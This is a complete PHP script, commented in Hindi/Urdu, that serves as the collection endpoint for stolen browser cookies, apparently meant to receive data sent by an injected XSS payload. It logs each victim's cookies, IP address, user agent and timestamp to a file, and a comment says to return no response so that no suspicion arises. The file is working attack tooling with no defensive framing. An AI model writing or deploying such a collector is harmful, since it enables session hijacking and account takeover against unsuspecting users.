<?php
// Cookies ko save karne ki file

// IP address aur time ke saath data store karo
$ip = $_SERVER['REMOTE_ADDR'];
$date = date('Y-m-d H:i:s');
$cookieData = isset($_GET['data']) ? $_GET['data'] : 'No cookies found';
$userAgent = $_SERVER['HTTP_USER_AGENT'];

// Data ko format karo
$logEntry = "IP: $ip | Time: $date | User-Agent: $userAgent | Cookies: $cookieData" . PHP_EOL;

// File mein likho (cookies.txt naam se save hoga)
file_put_contents('cookies.txt', $logEntry, FILE_APPEND | LOCK_EX);

// Kuch bhi response mat do taake suspicion na ho
?>